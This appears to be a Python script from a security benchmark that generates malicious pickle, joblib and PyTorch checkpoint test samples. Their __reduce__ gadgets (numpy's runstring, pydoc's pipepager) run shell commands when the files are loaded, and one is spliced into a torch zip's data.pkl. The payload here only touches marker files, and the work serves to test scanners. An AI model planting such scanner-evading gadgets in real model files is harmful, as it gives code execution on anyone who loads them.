#!/usr/bin/env python3
"""Build §4.5 T3.5 extra samples (#52–#55). Run: conda run -n picklecloak python3 scripts/build_t35_extra.py"""
import os
import pickle
import shutil
import tempfile
import zipfile
from pathlib import Path

import joblib
import torch
from numpy.testing._private.utils import runstring
from pydoc import pipepager

T35 = Path(__file__).resolve().parents[1] / "results/adv_benchmark/T3.5"
T35.mkdir(parents=True, exist_ok=True)


def build_pkl(path: Path, marker: str) -> None:
    payload = f'import os; os.system("touch {marker}")'

    class InPolicyGadget:
        def __reduce__(self):
            return (runstring, (payload, {}))

    with open(path, "wb") as f:
        pickle.dump(InPolicyGadget(), f, protocol=4)


def build_negative(path: Path, marker: str) -> None:
    class NegativeControl:
        def __reduce__(self):
            return (pipepager, (f"touch {marker}",))

    with open(path, "wb") as f:
        pickle.dump(NegativeControl(), f, protocol=4)


def build_pt(path: Path, marker: str) -> None:
    payload = f'import os; os.system("touch {marker}")'

    class Yolov5Gadget:
        def __reduce__(self):
            return (runstring, (payload, {}))

    payload_bytes = pickle.dumps(Yolov5Gadget(), protocol=4)
    with tempfile.TemporaryDirectory() as td:
        td_path = Path(td)
        base = td_path / "base.pt"
        patched = td_path / "patched.pt"
        torch.save({"placeholder": torch.tensor([1.0])}, base)
        with zipfile.ZipFile(base, "r") as zin:
            data_member = next(
                n for n in zin.namelist() if n == "data.pkl" or n.endswith("/data.pkl")
            )
            with zipfile.ZipFile(patched, "w") as zout:
                for item in zin.infolist():
                    if item.filename == data_member:
                        zout.writestr(item, payload_bytes)
                    else:
                        zout.writestr(item, zin.read(item.filename))
        shutil.move(patched, path)


def build_joblib(path: Path, marker: str) -> None:
    payload = f'import os; os.system("touch {marker}")'

    class DemoJoblibGadget:
        def __reduce__(self):
            return (runstring, (payload, {}))

    joblib.dump(DemoJoblibGadget(), path, compress=3)


def main() -> None:
    specs = [
        ("t35_inpolicy_demo.pkl", build_pkl, "/tmp/advbench_T35_inpolicy_demo_pkl_52"),
        ("t35_inpolicy_demo.joblib", build_joblib, "/tmp/advbench_T35_inpolicy_demo_joblib_53"),
        ("t35_inpolicy_yolov5.pt", build_pt, "/tmp/advbench_T35_yolov5_54"),
        ("t35_negative_control.pkl", build_negative, "/tmp/advbench_T35_negative_55"),
    ]
    for name, fn, marker in specs:
        out = T35 / name
        fn(out, marker)
        print(f"built {out} ({out.stat().st_size} bytes)")


if __name__ == "__main__":
    main()
